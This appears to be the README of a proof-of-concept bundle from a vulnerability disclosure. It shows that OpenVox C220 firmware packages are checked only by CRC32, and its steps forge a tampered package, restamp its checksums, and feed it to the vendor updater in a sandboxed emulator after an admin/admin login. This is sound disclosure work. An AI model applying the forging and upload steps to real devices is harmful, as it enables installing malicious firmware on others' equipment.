# PoC - OpenVox C220 (B16-18): unsigned firmware update

All vendor binaries run unmodified. Paths below are relative to the report directory (`poc/..`).

| File | Purpose |
|---|---|
| `zimg.py` | `.z` package parser and forger (`info`, `make`). Pure Python, CRC32 only - which is the point. |
| `ota_check.c`, `ota_flash_standin.c`, `build_ota_check.sh`, `run_l2.sh` | Level 2: harness that calls the firmware's own `libota.so` under `qemu-arm` (`<out>` as shipped; `<out>_flash` with a stand-in for the two NAND geometry queries) |
| `emu/stage.sh`, `emu/lab-init.sh` | Level 1: build a RAM-only boot image (vendor initramfs + `/customer` + `/app`) |
| `emu/vm_poc.py` | Level 1 driver: boot, default-credential login, upload, optional CGI run |
| `emu/cgi_run.sh` | runs inside the guest: feeds a package to `/webroot/cgi-bin/ota-upgrade-cgi` |
| `tools/lst_range.py`, `tools/libota_calls.py` | excerpts from an `llvm-objdump` listing of `libota.so` |
| `evidence/` | raw text evidence quoted in README.md and the `shot.py` specs of the screenshots |

## 1. Forge the package

```sh
FW=C220-unified-release-a001-a001-2.12.23.5.1-kavlT2025-11-26-11.08.37.z
WORK=../_work && mkdir -p "$WORK/img"
python3 -I zimg.py info  "$FW"                      # every CRC32 field of the vendor package
python3 -I zimg.py make  "$FW" "$WORK/img"          # t1_vendor.z  t2_tampered_stale_crc.z  t3_tampered_restamped.z
```
`t2` has 78 changed bytes and the shipped CRC32 fields, `t3` is the same edit with every CRC32 field recomputed
(`restamp(vendor) == vendor` is asserted first, so the restamper is known to be exact).

## 2. Level 2 - vendor updater under qemu-user

```sh
export PATH=$HOME/.conda/envs/iotverify/bin:$HOME/.local/go/bin:$PATH
bash emu/stage.sh "$FW" "$WORK/l1"                  # -> $WORK/l1/rootfs (initramfs, /customer, /app)
# lib symlinks are absolute in the firmware; make them relative for the host-side loader (scratch copy only)
python3 -I - "$WORK/l1/rootfs/lib" <<'EOF'
import os, sys
d = sys.argv[1]
for f in os.listdir(d):
    p = os.path.join(d, f)
    if os.path.islink(p) and os.readlink(p).startswith('/') and not os.path.exists(p):
        t = os.readlink(p); os.unlink(p); os.symlink(os.path.relpath(t, '/lib'), p)
EOF
sh build_ota_check.sh "$WORK/l1/rootfs" "$WORK/ota_check"
sh run_l2.sh "$WORK/l1/rootfs" "$WORK/ota_check" "$WORK/img" evidence/l2_qemu_user_transcript.txt
```
Expected: `t2` -> `APP file header bad crc 0x1d6b5d01 0x4805f6ec`, `t3` and `t1` -> identical vendor output,
ending at `partition info is error !` (no flash partition table in the jail). `run_l2.sh` runs each package in
`bwrap --bind / / --tmpfs /tmp --dev /dev`, so the files the updater would stage never reach the host `/tmp`.
Optional: the same with the geometry stand-in (`evidence/l2_flash_standin_transcript.txt`):
```sh
sh run_l2.sh "$WORK/l1/rootfs" "$WORK/ota_check_flash" "$WORK/img" "$WORK/l2_flash.txt"   # -> mtd_debug erase/write … /tmp/kernel
```

## 3. Level 1 - full system

```sh
export PATH=$HOME/.conda/envs/iotverify/bin:$HOME/.local/go/bin:$PATH
bash emu/stage.sh "$FW" "$WORK/l1"                  # -> $WORK/l1/extended.cpio.gz
# optional: packages inside the guest for the CGI run (/lab/img) and lab/cgi_run.sh
mkdir -p "$WORK/l1/pocimg/lab/img" && cp "$WORK/img/"*.z "$WORK/l1/pocimg/lab/img/" && cp emu/cgi_run.sh "$WORK/l1/pocimg/lab/"
( cd "$WORK/l1/pocimg" && find lab -print0 | LC_ALL=C sort -z | cpio --null --quiet --owner=0:0 -o -H newc ) > "$WORK/l1/pocimg.cpio"
cat "$WORK/l1/"{base,extra,overlay,props,pocimg}.cpio | gzip -1 > "$WORK/l1/poc.cpio.gz"
python3 -I emu/vm_poc.py --cpio "$WORK/l1/poc.cpio.gz" --img "$WORK/img" --out "$WORK/l1/run" --cgi
# without the packages inside the guest: --cpio "$WORK/l1/extended.cpio.gz" --img "$WORK/img" --out <dir>
```
The VM binds its forwarded port to 127.0.0.1 only (`restrict=on`) and is terminated in a `finally` block.
Expected: web up after ~28 s, login with `admin/admin`, upgrade page with `FORM_SOFTWARE`; uploads of `t2`,
`t3` and the genuine `t1` are all handled by XGUI and all fail for the lack of NAND (see README.md).

## Notes
- `stage.sh` needs `unsquashfs` and `cpio` (conda env `iotverify`); `build_ota_check.sh` needs `clang`/`lld`.
- The vendor BusyBox `sh` has no `{ ...; }` brace groups and no `sha256sum`.
- `_work/` is scratch and must be deleted afterwards; nothing in it is needed to read the evidence.
